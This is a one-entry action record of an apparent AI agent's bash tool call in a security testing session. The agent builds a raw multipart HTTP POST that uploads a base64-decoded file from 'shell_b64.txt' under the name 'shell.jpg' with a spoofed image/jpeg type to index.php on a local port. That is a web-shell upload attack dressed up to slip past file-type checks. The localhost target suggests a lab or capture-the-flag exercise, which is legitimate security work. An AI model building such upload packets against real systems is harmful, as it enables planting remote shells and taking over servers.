# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"python3 \u003c\u003c 'EOF'\nimport base64, json\nb64=open('/home/djx/Agent/Graduation project/.yakit-profile/aispace/1485_session_20261204_5ec6d/shell_b64.txt').read().strip()\nbound='BOUNDARY12345'\npart=(f'--{bound}\\r\\nContent-Disposition: form-data; name=\"userfile\"; filename=\"shell.jpg\"\\r\\nContent-Type: image/jpeg\\r\\n\\r\\n').encode()\npart+=base64.b64decode(b64)\npart+=f'\\r\\n--{bound}--\\r\\n'.encode()\nopen('/home/djx/Agent/Graduation project/.yakit-profile/aispace/1485_session_20261204_5ec6d/upload_packet.txt','wb').write(\n b'POST /index.php HTTP/1.1\\r\\nHost: 127.0.0.1:32863\\r\\nContent-Type: multipart/form-data; boundary='+bound.encode()+b'\\r\\nContent-Length: '+str(len(part)).encode()+b'\\r\\n\\r\\n'+part)\nprint('packet written', len(part))\nEOF"},"identifier":"build_upload_packet"}
```

